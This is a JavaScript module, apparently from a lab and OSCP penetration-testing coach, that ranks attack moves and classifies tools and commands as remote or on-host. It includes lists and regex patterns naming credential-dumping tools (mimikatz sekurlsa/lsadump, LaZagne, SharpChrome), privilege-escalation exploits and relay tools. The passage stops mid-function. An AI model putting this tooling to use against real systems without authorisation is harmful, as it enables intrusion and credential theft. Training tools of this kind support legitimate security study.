/*!
 * obol engine - pack.js
 * Methodology packs: fact-gated actions loaded from data, plus the planner. An Action is
 * a methodology branch expressed as data: what facts must already be proven (`requires_*`),
 * what a successful run can prove (`produces`, as fact kinds), and - conservatively - what
 * it does *not* prove. The planner asks which actions the current facts unlock, which are
 * blocked and why, and ranks the unlocked ones by the phase/frontier model.
 *
 * Faithful JS port of 
 */
(function (root) {
  'use strict';
  var OBOL = root.OBOL = root.OBOL || {};
  var P = OBOL.phases;

  var DEFAULT_PACK = 'ad_2026_09';
  // Action packs loaded together by the planner (order is load order only; the planner
  // ranks by each action's priority + phase, not pack order).
  var PACK_NAMES = [
    'ad_2026_09', 'web_2026_09', 'recon_2026_09',
    'linux_privesc_2026_09', 'windows_privesc_2026_09',
    'obol_local_pivot_2026_09', 'obol_flag_hunt_2026_09',
    'findings_checks_2026_09', 'credential_access_2026_09',
    'web_exploit_checks_2026_09', 'database_2026_09',
    'cracking_2026_09', 'pivoting_2026_09', 'shells_2026_09',
  ];

  // ------------------------------------------------------- locus & scope --
  // Two teaching/ranking dimensions every move carries. Both honor an explicit pack field when present
  // (d.locus / d.scope) and otherwise DERIVE from the move's tool + gates, so new moves get a sensible
  // default with zero data churn and the handful of judgment calls can be pinned in the override maps.
  //
  // locus - where you operate relative to the target host, lowest-friction first:
  //   'R' remote/offline from Kali · 'F' one-shot code-exec on the box · 'I' interactive on-host session.
  // The coach prefers R, then F, then I: staying off-host is faster and safer in a timed lab, and the
  // on-host parsers are a safety net for when you are legitimately on the box, never a nudge to go there.
  var LOCUS_REMOTE = { // run from Kali against the target, or offline on Kali - off-host either way
    nmap: 1, rustscan: 1, masscan: 1, dig: 1, nslookup: 1, ffuf: 1, gobuster: 1, feroxbuster: 1, dirb: 1,
    curl: 1, wget: 1, nikto: 1, wpscan: 1, whatweb: 1, 'gobuster-vhost': 1,
    nxc: 1, netexec: 1, crackmapexec: 1, cme: 1, ldapsearch: 1, windapsearch: 1, smbmap: 1, smbclient: 1,
    rpcclient: 1, enum4linux: 1, 'enum4linux-ng': 1, bloodyad: 1, showmount: 1, mount: 1,
    kerbrute: 1, sprayhound: 1, targetedkerberoast: 1, certipy: 1, pywhisker: 1, kinit: 1, 'gpp-decrypt': 1,
    'zerologon-scan': 1, sccmhunter: 1, pygpoabuse: 1,
    ntlmrelayx: 1, responder: 1, coercer: 1, mitm6: 1,
    hydra: 1, medusa: 1, sshpass: 1, ssh: 1, xfreerdp: 1, rdesktop: 1, mysql: 1, 'evil-winrm': 1,
    hashcat: 1, john: 1, openssl: 1, 'bloodhound-python': 1, bloodhound: 1, msfvenom: 1, metasploit: 1,
    nc: 1, ncat: 1, ntpdate: 1,
  };
  var LOCUS_ONHOST_INTERACTIVE = { // need a live session on the box (a .NET/PS tool, a dumper, a PEAS run)
    mimikatz: 1, rubeus: 1, powerview: 1, sharphound: 1, sharpwsus: 1, sharpsccm: 1,
    winpeas: 1, linpeas: 1, 'privesccheck': 1, powerup: 1, seatbelt: 1, 'les.sh': 1,
  };
  var LOCUS_ONHOST_ONESHOT = { // a single command you can fire through limited exec, no interactive shell
    cmd: 1, sh: 1, bash: 1, powershell: 1, pwsh: 1, nltest: 1, klist: 1, whoami: 1, net: 1,
  };
  var LOCUS_ONHOST_FACTS = { // a gate that can only be satisfied once you already hold the box
    'foothold.windows': 1, 'foothold.linux': 1, 'foothold.webshell': 1, 'access.shell': 1,
    'access.system': 1, 'access.admin': 1, 'access.desktop': 1, 'access.root': 1,
  };
  var LOCUS_OVERRIDE = {
    // impacket psexec/wmiexec/etc. and *.py coercers are launched FROM Kali even when they land a shell.
    // These are caught by the impacket-/.py rules below; pin only genuine exceptions here, by move id.
  };
  function isOnhostGateFact(g) {
    return !!(LOCUS_ONHOST_FACTS[g] || /^privesc\.|^blocker\.potato/.test(String(g || '')));
  }
  function deriveLocus(d) {
    if (d.locus) return d.locus;
    if (LOCUS_OVERRIDE[d.id]) return LOCUS_OVERRIDE[d.id];
    var reqAll = d.requires_all || [];
    if (reqAll.indexOf('foothold.linux') >= 0 || reqAll.indexOf('foothold.windows') >= 0) return 'F';
    var tl = (d.tools && d.tools.length ? d.tools : [d.tool || '']).map(function (t) { return String(t || '').toLowerCase(); });
    var anyRemote = tl.some(function (t) { return LOCUS_REMOTE[t] || t.indexOf('impacket-') === 0 || /\.py$/.test(t); });
    if (anyRemote) return 'R';
    if (tl.some(function (t) { return LOCUS_ONHOST_INTERACTIVE[t]; })) return 'I';
    if (tl.some(function (t) { return LOCUS_ONHOST_ONESHOT[t]; })) return 'F';
    // Tool unknown: fall back to the gates. A move that can only run once you hold the box is on-host.
    var gates = reqAll.concat(d.requires_any || []);
    for (var i = 0; i < gates.length; i++) if (isOnhostGateFact(gates[i])) return 'F';
    return 'R'; // default: the remote-first assumption
  }

  // ---- per-COMMAND locus, for the Next Steps Remote/On-Host toggle ---------------------------------
  // This is a DIFFERENT axis from the move-level ranking locus above. The ranking locus asks "where is it
  // launched from" (prefer off-host). This asks the question a learner actually cares about: "does this
  // command put me ON the host?" - because OSCP only counts a flag read from a session on the target. By
  // this axis a tool that hands you a shell (ssh, evil-winrm, rdp, psexec) is ON-HOST even though it is
  // launched from Kali; a tool that only interrogates or acts on the host from Kali (nmap, nxc, hydra) is
  // REMOTE. A command may pin its own locus with d.locus on the command object for the rare odd case.
  var CMD_ONHOST_SESSION = { // hands you an interactive session ON the box
    ssh: 1, sshpass: 1, 'evil-winrm': 1, winrs: 1, telnet: 1, rlogin: 1, rsh: 1,
    xfreerdp: 1, rdesktop: 1, 'xfreerdp3': 1, mstsc: 1,
    psexec: 1, wmiexec: 1, smbexec: 1, atexec: 1, dcomexec: 1,
    'impacket-psexec': 1, 'impacket-wmiexec': 1, 'impacket-smbexec': 1, 'impacket-atexec': 1, 'impacket-dcomexec': 1,
    'psexec.py': 1, 'wmiexec.py': 1, 'smbexec.py': 1,
  };
  var CMD_ONHOST_RUN = { // a command you type once you already hold a session on the box
    cmd: 1, sh: 1, bash: 1, zsh: 1, powershell: 1, pwsh: 1, 'cmd.exe': 1,
    cat: 1, type: 1, find: 1, ls: 1, dir: 1, whoami: 1, id: 1, hostname: 1, ipconfig: 1, ifconfig: 1,
    net: 1, 'net.exe': 1, nltest: 1, klist: 1, reg: 1, schtasks: 1, sc: 1, wmic: 1, dsquery: 1,
    mimikatz: 1, rubeus: 1, 'rubeus.exe': 1, powerview: 1, sharphound: 1, 'sharphound.exe': 1,
    winpeas: 1, 'winpeas.exe': 1, linpeas: 1, 'linpeas.sh': 1, privesccheck: 1, powerup: 1, seatbelt: 1, 'les.sh': 1,
    pspy: 1, pspy64: 1, godpotato: 1, printspoofer: 1, juicypotato: 1, 'comsvcs.dll': 1, rundll32: 1,
    sharpwsus: 1, sharpsccm: 1, lxc: 1, lxd: 1, docker: 1, kubectl: 1, systemctl: 1, uname: 1, sudo: 1, sudoedit: 1,
    certutil: 1, juicypotatong: 1, accesschk: 1, 'accesschk.exe': 1, icacls: 1, msiexec: 1, fodhelper: 1,
    diskshadow: 1, procmon: 1, screen: 1, tmux: 1, wsl: 1, busctl: 1, ln: 1, unzip: 1, strings: 1,
    gcc: 1, 'g++': 1, cc: 1, make: 1, getcap: 1, getfacl: 1, setfacl: 1, crontab: 1, ps: 1, env: 1,
    'ligolo-agent': 1,
    whisker: 1, 'whisker.exe': 1, krbrelayup: 1, 'krbrelayup.exe': 1,
    certify: 1, 'certify.exe': 1, sharpgpoabuse: 1, 'sharpgpoabuse.exe': 1,
    semanagevolumeexploit: 1, 'semanagevolumeexploit.exe': 1,
    eoploaddriver: 1, 'eoploaddriver.exe': 1, exploitcapcom: 1, 'exploitcapcom.exe': 1,
  };
  function isRemoteKaliCommand(cmd, t) {
    var run = String((cmd && cmd.run) || '').trim();
    if (!run) return false;
    if ((t === 'net' || t === 'net.exe') && /^net\s+rpc\b/i.test(run)) return true;
    if (t === 'sh' || t === 'bash' || t === 'zsh') {
      if (/^(?:sudo\s+)?(?:nxc|netexec|crackmapexec|cme|kerbrute|ldapsearch|impacket-\S+|python3?\s+\S*(?:impacket|set_empty_pw|windows-exploit-suggester)|responder|ntlmrelayx(?:\.py)?|export\s+KRB5CCNAME=|sort\s+-u\b|grep\s+-(?:h|ri|rhoE)\b|jq\s+-r\s+.*\/tmp\/nxc|msfvenom\b|wesng\b|mount\s+-t\s+nfs\s+\{\{target\}\}|curl\b|for\s+\w+\s+in\s+.*;\s*do\s+curl|java\s+-jar\s+(?:ysoserial|jenkins-cli)|cd\s+gitloot\b|svn\s+log\b|ls\s+\/usr\/share\/webshells|cp\s+\/usr\/share\/webshells)/i.test(run)) return true;
      if (/\/etc\/hosts\b|\/etc\/responder\b|base64\s+-d\b|import\s+jwt\b|<\?php\b|<script>|Create TWO accounts/i.test(run)) return true;
      if (/\b(?:nxc|netexec|kerbrute|ldapsearch|impacket-\S+|responder|ntlmrelayx)\b/i.test(run) && /\{\{target\}\}|\{\{dc_ip\}\}|\{\{dc_fqdn\}\}/.test(run)) return true;
    }
    return false;
  }
  // on-host if the command (or its tool) pins it, or its tool grants / runs within a session; else remote.
  function commandLocus(cmd) {
    if (!cmd) return 'remote';
    if (cmd.locus === 'onhost' || cmd.locus === 'remote') return cmd.locus;
    var t = String((cmd.tool || cmd.tools && cmd.tools[0] || '')).toLowerCase();
    if (isRemoteKaliCommand(cmd, t)) return 'remote';
    if (CMD_ONHOST_SESSION[t] || CMD_ONHOST_RUN[t]) return 'onhost';
    return 'remote';
  }
  // Authentication context uses where the command is entered, independently of
  // the UI posture above. A remote session launcher still needs remote proof.
  function commandExecutionLocus(cmd) {
    if (!cmd) return 'remote';
    if (cmd.executionLocus === 'onhost' || cmd.executionLocus === 'remote') return cmd.executionLocus;
    if (cmd.locus === 'remote') return 'remote';
    var runTrim = String((cmd && cmd.run) || '').trim();
    if (/^(?:upload|download)\s+/i.test(runTrim)) return 'onhost';
    var t = String((cmd.tool || cmd.tools && cmd.tools[0] || '')).toLowerCase();
    if (cmd.locus === 'onhost' && !CMD_ONHOST_SESSION[t]) return 'onhost';
    if (isRemoteKaliCommand(cmd, t)) return 'remote';
    return CMD_ONHOST_RUN[t] ? 'onhost' : 'remote';
  }
  function commandIsOnHost(cmd) { return commandLocus(cmd) === 'onhost'; }
  // A move's command loci at a glance: does it offer remote commands, on-host commands, or both? The
  // Remote/On-Host toggle only appears when a move genuinely spans both eligible, plausible commands.
  function moveCommandLoci(move, facts) {
    var r = false, h = false, cs = (move && move.commands) || [];
    for (var i = 0; i < cs.length; i++) {
      if (commandSettled(cs[i], facts)) continue;
      if (facts && facts.forAction && move && typeof move.eligible === 'function' && !move.eligible(facts.forAction(move, cs[i]))) continue;
      if (!commandIsEligible(cs[i], facts, move)) continue;
      if (commandIsOnHost(cs[i])) h = true; else r = true;
      if (r && h) break;
    }
    return { remote: r, onhost: h, both: r && h };
  }
  // The toggle's default side: Remote everywhere (off-host is faster and safer) EXCEPT a flag-capture move,
  // which must default On-Host because a remote flag read scores zero on the exam.
  var OBJECTIVE_FLAG_RE = /^objective\.(flag|local_flag|root_flag)$/;
  function defaultCommandLocus(move, facts) {
    // A recovered credential can be tested by a remote proof attempt before an
    // elevated session exists. Show that attempt first when no on-host launcher is open.
    if (facts && move && move.credential_probe) {
      var probeFacts2 = facts.forAction ? facts.forAction(move, (move.commands || [])[0]) : facts;
      var hasInteractiveShellPort = probeFacts2.has('winrm.reachable') || probeFacts2.has('port:5985') || probeFacts2.has('rdp.reachable') || probeFacts2.has('port:3389');
      if (!probeFacts2.has('access.admin') && !probeFacts2.has('access.system') && !hasInteractiveShellPort && credentialProbeAllowed(move, probeFacts2)) return 'remote';
    }
    var prod = (move && move.produces) || [];
    var isShellOrFlagMove = !!(move && (move.transition === 'foothold_win' || move.id === 'win-interactive-shell'));
    for (var i = 0; i < prod.length; i++) {
      if (OBJECTIVE_FLAG_RE.test(prod[i])) { isShellOrFlagMove = true; break; }
    }
    if (isShellOrFlagMove) {
      var hasSessionOrLauncher = !facts || (
        facts.has('foothold.windows') || facts.has('foothold.linux') ||
        facts.has('winrm.authenticated') || facts.has('ssh.authenticated') ||
        facts.has('access.shell') || facts.has('access.admin_shell') ||
        facts.has('access.desktop') || facts.has('access.system') || facts.has('access.root') ||
        ((move.commands || []).some(function (c) {
          var t = String((c && (c.tool || (c.tools && c.tools[0]))) || '').toLowerCase();
          if (!CMD_ONHOST_SESSION[t] || commandLocus(c, move) !== 'onhost') return false;
          var cf = facts.forAction ? facts.forAction(move, c) : facts;
          if ((move.eligible && !move.eligible(cf)) || !commandIsEligible(c, cf, move)) return false;
          if (root.OBOL && root.OBOL.command && root.OBOL.command.commandPortFeasible) {
            if (root.OBOL.command.commandPortFeasible(c, cf).feasible === false) return false;
          }
          return true;
        }))
      );
      if (hasSessionOrLauncher) return 'onhost';
    }
    var loci = moveCommandLoci(move, facts);
    if (loci.onhost && !loci.remote) return 'onhost';
    if (loci.remote && !loci.onhost) return 'remote';
    if (loci.both && move && Array.isArray(move.commands)) {
      var primR = false, primH = false;
      for (var pi = 0; pi < move.commands.length; pi++) {
        var pc = move.commands[pi];
        if (!pc || pc.alt) continue;
        if (commandSettled(pc, facts)) continue;
        if (facts && facts.forAction && typeof move.eligible === 'function' && !move.eligible(facts.forAction(move, pc))) continue;
        if (!commandIsEligible(pc, facts, move)) continue;
        if (commandIsOnHost(pc)) primH = true; else primR = true;
      }
      if (primH && !primR) return 'onhost';
      if (primR && !primH) return 'remote';
      if (move.id === 'jdwp-local-privesc' && primR && facts && typeof facts.has === 'function'
        && facts.has('ssh.authenticated')) {
        return 'remote';
      }
      if (move.id === 'windows-custom-binary-triage' && primH && facts && typeof facts.has === 'function'
        && !facts.has('ssh.authenticated') && !facts.has('winrm.authenticated')
        && typeof facts.values === 'function'
        && (facts.values('privesc.custom_binary') || []).some(function (cv) {
          return cv && (String(cv.context || '').toLowerCase() === 'service' || Boolean(cv.service) || Boolean(cv.run_as));
        })) {
        return 'onhost';
      }
      if ((move.prefer_remote || (move.id === 'sebackup-serestore-abuse' && facts && typeof facts.has === 'function' && facts.has('privesc.semanagevolume') && !facts.has('privesc.sebackup') && !facts.has('privesc.serestore'))) && primR) {
        var rcEng = facts && facts._resolvedContext && facts._resolvedContext.engagement;
        var rcTgt = (facts && facts._resolvedContext && facts._resolvedContext.target) || '';
        var hasOnHostStepStarted = !!(rcEng && Array.isArray(rcEng.activities) && rcEng.activities.some(function (a) {
          if (!a || (a.action_id || a.actionId) !== move.id) return false;
          var aTgt = a.target || (/^host:/.test(a.scope || '') ? a.scope.slice(5) : '');
          if (rcTgt && aTgt && aTgt !== rcTgt) return false;
          return a.locus === 'onhost' || /\b(?:Test-Path|download\s+(?:SAM|SYSTEM))\b/i.test(String(a.command || '') + '\n' + String(a.output || a.stdout || ''));
        }));
        if (!hasOnHostStepStarted) return 'remote';
      }
    }
    var hasInteractiveWinrm = !!(facts && typeof facts.values === 'function' && (facts.values('winrm.authenticated') || []).some(function (v) {
      return v && (v.tool === 'evil-winrm' || v.tool === 'evil-winrm-py');
    }));
    if (move && loci.onhost && facts && (facts.has('foothold.windows') || facts.has('foothold.linux') || facts.has('access.shell') || facts.has('access.admin_shell') || facts.has('access.desktop') || hasInteractiveWinrm)) {
      var reqs = [].concat(move.requires_all || [], move.requires_any || []);
      var hasRemoteExecForPpl = move.id === 'post-proof-loot-sweep' && loci.remote && (
        facts.has('smb.authenticated') || facts.has('ssh.authenticated')
        || ((facts.has('access.admin') || facts.has('access.system')) && (facts.has('port:445') || facts.has('port:135')))
      );
      var isLocalOrPostFoothold = !hasRemoteExecForPpl && (
        move.phase === 'escalate' || move.phase === 'privesc'
        || /^(?:mysql|postgres|redis|mongodb|sqlite|mssql)-(?:login|loot|enum|rce|file-read|udf-privesc)$|^(?:windows|linux)-enum$|^local-|^post-proof-loot-sweep$|^stored-credentials$|^defense-enum$|^linux-loot-hunt$|^windows-privesc-/.test(move.id || '')
        || reqs.some(function (r) { return /^(?:foothold\.|access\.(?:shell|admin_shell|desktop)|privesc\.|scan\.local\.)/.test(r); })
      );
      if (isLocalOrPostFoothold) return 'onhost';
    }
    return 'remote';
  }

  var STAGED_ONHOST_TOOLS = [
    { key: 'mimikatz', file: 'mimikatz.exe', os: 'windows', label: 'mimikatz.exe', re: /\bmimikatz(?:\.exe)?\b|(?:^|\s)(?:privilege::debug|sekurlsa::|lsadump::|dpapi::|kerberos::|crypto::|token::elevate|vault::)/i },
    { key: 'rubeus', file: 'Rubeus.exe', os: 'windows', label: 'Rubeus.exe', re: /\brubeus(?:\.exe)?\b/i },
    { key: 'sharphound', file: 'SharpHound.exe', os: 'windows', label: 'SharpHound.exe', re: /\bsharphound(?:\.exe|\.ps1)?\b|\bInvoke-BloodHound\b/i },
    { key: 'powerview', file: 'PowerView.ps1', os: 'windows', label: 'PowerView.ps1', re: /\bpowerview(?:\.ps1)?\b|\b(?:Get-NetDomain|Get-NetUser|Get-NetGroup|Get-NetComputer|Get-NetSession|Get-DomainUser|Get-DomainGroup|Get-DomainGroupMember|Get-DomainComputer|Get-DomainObjectAcl|Get-ObjectAcl|Add-DomainObjectAcl|Find-LocalAdminAccess|Find-InterestingDomainAcl|Invoke-ShareFinder|Get-DomainTrust|Convert-SidToName|Set-DomainUserPassword)\b/i },
    { key: 'powerup', file: 'PowerUp.ps1', os: 'windows', label: 'PowerUp.ps1', re: /\bpowerup(?:\.ps1)?\b|\bInvoke-AllChecks\b|\bWrite-ServiceBinary\b|\bInstall-ServiceBinary\b|\bInvoke-ServiceAbuse\b/i },
    { key: 'powerupsql', file: 'PowerUpSQL.ps1', os: 'windows', label: 'PowerUpSQL.ps1', re: /\bpowerupsql(?:\.ps1)?\b|\bGet-SQLInstanceDomain\b/i },
    { key: 'winpeas-any', file: 'winPEASany.exe', os: 'windows', label: 'winPEASany.exe', re: /\bwinpeasany(?:\.exe)?\b/i },
    { key: 'winpeas-bat', file: 'winPEAS.bat', os: 'windows', label: 'winPEAS.bat', re: /\bwinpeas\.bat\b/i },
    { key: 'winpeas', file: 'winPEASx64.exe', os: 'windows', label: 'winPEASx64.exe', re: /\bwinpeas[a-z0-9_-]*(?:\.exe|\.bat|\.ps1)?\b/i },
    { key: 'privesccheck', file: 'PrivescCheck.ps1', os: 'windows', label: 'PrivescCheck.ps1', re: /\bprivesccheck(?:\.ps1)?\b|\bInvoke-PrivescCheck\b/i },
    { key: 'seatbelt', file: 'Seatbelt.exe', os: 'windows', label: 'Seatbelt.exe', re: /\bseatbelt(?:\.exe)?\b/i },
    { key: 'sharpup', file: 'SharpUp.exe', os: 'windows', label: 'SharpUp.exe', re: /\bsharpup(?:\.exe)?\b/i },
    { key: 'printspoofer', file: 'PrintSpoofer64.exe', os: 'windows', label: 'PrintSpoofer64.exe', re: /\bprintspoofer(?:64|32)?(?:\.exe)?\b/i },
    { key: 'ligolo_agent_win', file: 'agent.exe', os: 'windows', label: 'agent.exe', re: /(?:^|[\\/\s])agent\.exe\b/i },
    { key: 'godpotato', file: 'GodPotato-NET4.exe', os: 'windows', label: 'GodPotato-NET4.exe', re: /\bgodpotato[a-z0-9_-]*(?:\.exe)?\b/i },
    { key: 'sigmapotato', file: 'SigmaPotato.exe', os: 'windows', label: 'SigmaPotato.exe', re: /\bsigmapotato(?:\.exe)?\b/i },
    { key: 'juicypotato', file: 'JuicyPotato.exe', os: 'windows', label: 'JuicyPotato.exe', re: /\bjuicypotato(?:ng)?(?:\.exe)?\b/i },
    { key: 'sweetpotato', file: 'SweetPotato.exe', os: 'windows', label: 'SweetPotato.exe', re: /\bsweetpotato(?:\.exe)?\b/i },
    { key: 'roguepotato', file: 'RoguePotato.exe', os: 'windows', label: 'RoguePotato.exe', re: /\broguepotato(?:\.exe)?\b/i },
    { key: 'runascs', file: 'RunasCs.exe', os: 'windows', label: 'RunasCs.exe', re: /\brunascs(?:\.exe)?\b|\bInvoke-RunasCs\b/i },
    { key: 'certify', file: 'Certify.exe', os: 'windows', label: 'Certify.exe', re: /\bcertify(?:\.exe)?\b/i },
    { key: 'whisker', file: 'Whisker.exe', os: 'windows', label: 'Whisker.exe', re: /\bwhisker(?:\.exe)?\b/i },
    { key: 'krbrelayup', file: 'KrbRelayUp.exe', os: 'windows', label: 'KrbRelayUp.exe', re: /\bkrbrelayup(?:\.exe)?\b/i },
    { key: 'sharpgpoabuse', file: 'SharpGPOAbuse.exe', os: 'windows', label: 'SharpGPOAbuse.exe', re: /\bsharpgpoabuse(?:\.exe)?\b/i },
    { key: 'sharpsccm', file: 'SharpSCCM.exe', os: 'windows', label: 'SharpSCCM.exe', re: /\bsharpsccm(?:\.exe)?\b/i },
    { key: 'sharpwsus', file: 'SharpWSUS.exe', os: 'windows', label: 'SharpWSUS.exe', re: /\bsharpwsus(?:\.exe)?\b/i },
    { key: 'sharprdp', file: 'SharpRDP.exe', os: 'windows', label: 'SharpRDP.exe', re: /\bsharprdp(?:\.exe)?\b/i },
    { key: 'sharpdpapi', file: 'SharpDPAPI.exe', os: 'windows', label: 'SharpDPAPI.exe', re: /\bsharpdpapi(?:\.exe)?\b/i },
    { key: 'sharpchrome', file: 'SharpChrome.exe', os: 'windows', label: 'SharpChrome.exe', re: /\bsharpchrome(?:\.exe)?\b/i },
    { key: 'lazagne', file: 'lazagne.exe', os: 'windows', label: 'lazagne.exe', re: /\blazagne(?:\.exe)?\b/i },
    { key: 'snaffler', file: 'Snaffler.exe', os: 'windows', label: 'Snaffler.exe', re: /\bsnaffler(?:\.exe)?\b/i },
    { key: 'accesschk', file: 'accesschk64.exe', os: 'windows', label: 'accesschk64.exe', re: /\baccesschk(?:64)?(?:\.exe)?\b/i },
    { key: 'psexec_sysinternals', file: 'PsExec64.exe', os: 'windows', label: 'PsExec64.exe', re: /(?:^|[\\/\s])psexec(?:64)?\.exe\b/i },
    { key: 'procdump', file: 'procdump64.exe', os: 'windows', label: 'procdump64.exe', re: /\bprocdump(?:64)?(?:\.exe)?\b/i },
    { key: 'hollows_hunter', file: 'hollows_hunter.exe', os: 'windows', label: 'hollows_hunter.exe', re: /\bhollows_hunter(?:\.exe)?\b/i },
    { key: 'nc64', file: 'nc64.exe', os: 'windows', label: 'nc64.exe', re: /\bnc(?:64)?\.exe\b/i },
    { key: 'plink', file: 'plink.exe', os: 'windows', label: 'plink.exe', re: /\bplink(?:\.exe)?\b/i },
    { key: 'domainpasswordspray', file: 'DomainPasswordSpray.ps1', os: 'windows', label: 'DomainPasswordSpray.ps1', re: /\bDomainPasswordSpray(?:\.ps1)?\b|\bInvoke-DomainPasswordSpray\b/i },
    { key: 'powermad', file: 'Powermad.ps1', os: 'windows', label: 'Powermad.ps1', re: /\bPowermad(?:\.ps1)?\b|\bNew-MachineAccount\b/i },
    { key: 'adpeas', file: 'adPEAS.ps1', os: 'windows', label: 'adPEAS.ps1', re: /\badPEAS(?:\.ps1)?\b|\bInvoke-adPEAS\b/i },
    { key: 'azure_ad_connect', file: 'Azure-AD-Connect.ps1', os: 'windows', label: 'Azure-AD-Connect.ps1', re: /\bAzure-AD-Connect(?:\.ps1)?\b/i },
    { key: 'linpeas', file: 'linpeas.sh', os: 'linux', label: 'linpeas.sh', re: /\blinpeas(?:\.sh)?\b/i },
    { key: 'pspy', file: 'pspy64', os: 'linux', label: 'pspy64', re: /\bpspy(?:64|32)?\b/i },
    { key: 'lse', file: 'lse.sh', os: 'linux', label: 'lse.sh', re: /(?:^|[\\/\s])lse\.sh\b/i },
    { key: 'linenum', file: 'LinEnum.sh', os: 'linux', label: 'LinEnum.sh', re: /\bLinEnum(?:\.sh)?\b/i },
    { key: 'les', file: 'les.sh', os: 'linux', label: 'les.sh', re: /(?:^|[\\/\s])les\.sh\b|\blinux-exploit-suggester(?:\.sh)?\b/i },
    { key: 'eoploaddriver', file: 'EoPLoadDriver.exe', os: 'windows', label: 'EoPLoadDriver.exe', re: /\beoploaddriver(?:\.exe)?\b/i },
    { key: 'exploitcapcom', file: 'ExploitCapcom.exe', os: 'windows', label: 'ExploitCapcom.exe', re: /\bexploitcapcom(?:\.exe)?\b/i },
    { key: 'capcom.sys', file: 'Capcom.sys', os: 'windows', label: 'Capcom.sys', re: /\bcapcom\.sys\b/i },
    { key: 'semanagevolumeexploit', file: 'SeManageVolumeExploit.exe', os: 'windows', label: 'SeManageVolumeExploit.exe', re: /\bsemanagevolumeexploit(?:\.exe)?\b/i },
    { key: 'tzres.dll', file: 'tzres.dll', os: 'windows', label: 'tzres.dll', re: /\btzres\.dll\b/i }
  ];

  function requiredStagedTools(cmd, facts) {
    if (!cmd) return [];
    if (commandLocus(cmd) !== 'onhost') return [];
    var runStr = String(cmd.run || '');
    var found = [];
    for (var i = 0; i < STAGED_ONHOST_TOOLS.length; i++) {
      var st = STAGED_ONHOST_TOOLS[i];
      if (st.re.test(runStr)) found.push(st);
    }
    if (/\bchisel\.exe\b/i.test(runStr)) found.push({ key: 'chisel_win', file: 'chisel.exe', os: 'windows', label: 'chisel.exe' });
    if (/(?:^|[\\/\s])\.?\/?chisel\s+(?:client|server)\b/i.test(runStr)) found.push({ key: 'chisel_linux', file: 'chisel', os: 'linux', label: 'chisel' });
    return found;
  }

  function requiredStagedTool(cmd, facts) {
    var list = requiredStagedTools(cmd, facts);
    return list.length > 0 ? list[0] : null;
  }

  function isToolStagedOnHost(cmdOrTool, facts, opts) {
    if (!cmdOrTool) return true;
    var st = (cmdOrTool.key && cmdOrTool.file) ? cmdOrTool : requiredStagedTool(cmdOrTool, facts);
    if (!st) return true;
    var wantKey = String(st.key || '').toLowerCase();
    var wantFile = String(st.file || '').toLowerCase();
    var wantStem = wantFile.replace(/\.(?:exe|ps1|sh|bat|py)$/i, '');
    if (facts && typeof facts.values === 'function') {
      var stagedVals = facts.values('host.tool_staged') || [];
      for (var i = 0; i < stagedVals.length; i++) {
        var v = stagedVals[i];
        if (!v) continue;
        var vk = String(v.tool || v.key || '').toLowerCase();
        var vf = String(v.file || v.filename || v.path || '').split(/[\\/]/).pop().toLowerCase();
        var vStem = vf.replace(/\.(?:exe|ps1|sh|bat|py)$/i, '');
        if ((wantKey && vk === wantKey) || (wantFile && vf === wantFile) || (wantStem && (vk === wantStem || vStem === wantStem))) {
          return true;
        }
      }
    }
    if (!(opts && opts.factsOnly) && wantKey && OBOL.store && typeof OBOL.store.active === 'function') {
      var eng = OBOL.store.active();
      var pd = eng && eng.ui && eng.ui.prepDone;
      if (pd) {
        var tgtIp = (facts && (facts._targetIp || (facts.context && facts.context.target) || (facts._resolvedContext && facts._resolvedContext.target)))
          || (eng && eng.params && eng.params.target)
          || 'host';
        if (pd['stage:' + tgtIp + ':' + wantKey] || pd['stage:host:' + wantKey] || pd['stage_tool:' + tgtIp + ':' + wantKey] || pd['stage_tool:host:' + wantKey]) return true;
      }
    }
    return false;
  }

  // ---- house toolkit preference ----------------------------------------------------------------
  // NetExec (nxc) is the house tool for the SMB/LDAP/WinRM/RDP/MSSQL/FTP surface. When a move offers the
  // same job through nxc AND an overlapping legacy tool (smbmap, enum4linux(-ng), rpcclient, smbclient),
  // the nxc command is the default shown, and among nxc commands a SWITCHLESS probe (connect + auth, no
  // action switch) leads so "do I even have anonymous/credentialed access?" is answered before the heavy
  // enumeration runs. This is ONE global rule expressed as tool-class DATA (the same shape as LOCUS_REMOTE),
  // applied as a tie-break and a default-pick, never a per-move hand-tuned rank.
  var PREFERRED_TOOLKIT = { nxc: 1, netexec: 1, crackmapexec: 1, cme: 1, 'bloodhound-python': 1 };
  function commandTool(cmd) {
    var t = String((cmd && (cmd.tool || (cmd.tools && cmd.tools[0]))) || '').toLowerCase();
    if (t) return t;
    var m = String((cmd && cmd.run) || '').trim().match(/^(\S+)/);
    return m ? m[1].toLowerCase() : '';
  }
  function commandToolkitRank(cmd) { return PREFERRED_TOOLKIT[commandTool(cmd)] ? 0 : 1; }
  // nxc flags that only connect/authenticate (not an action). A command whose only flags are these is a
  // bare probe. Everything else after the target (--shares, --users, --rid-brute, -M <module>, -x, …) is an
  // action, so the command is NOT a switchless probe.
  var NXC_CONN_FLAGS = { '-u': 1, '-p': 1, '-d': 1, '-H': 1, '-k': 1, '--port': 1, '--local-auth': 1,
    '--hashes': 1, '--aesKey': 1, '--domain': 1, '--kdcHost': 1, '--no-pass': 1 };
  function isSwitchlessProbe(cmd) {
    if (commandToolkitRank(cmd) !== 0) return false;
    var toks = String((cmd && cmd.run) || '').trim().split(/\s+/);
    for (var i = 3; i < toks.length; i++) {   // 0=nxc 1=proto 2=target; scan the remainder
      var t = toks[i];
      if (t.charAt(0) !== '-') continue;       // a value (e.g. '' after -u) or a bare token, not a flag
      if (!NXC_CONN_FLAGS[t]) return false;    // a real action flag or module -> not a bare probe
    }

    return true;
  }
  function analyzeSudoSwitchState(facts) {
    var out = { sudoUser: '', needsSwitch: false, switchedViaSu: false, hasInteractiveForSudoU: false };
    if (!facts) return out;
    function collectVals(kind) {
      var outVals = (typeof facts.values === 'function' ? (facts.values(kind) || []) : []).slice();
      var allScoped = facts._resolvedContext && Array.isArray(facts._resolvedContext.allScopedFacts)
        ? facts._resolvedContext.allScopedFacts : null;
      if (allScoped) {
        for (var ai = 0; ai < allScoped.length; ai++) {
          var af = allScoped[ai];
          if (af && (!af.state || af.state === 'supported') && af.kind === kind && af.value) {
            if (outVals.indexOf(af.value) < 0) outVals.push(af.value);
          }
        }
      }
      return outVals;
    }
    var srVals = collectVals('privesc.sudo_rights');
    if (!srVals.length) return out;
    var sudoU = '';
    for (var si = srVals.length - 1; si >= 0; si--) {
      var sv = srVals[si];
      var cand = String((sv && (sv.user || sv.principal)) || '').trim();
      if (cand) { sudoU = cand; break; }
    }
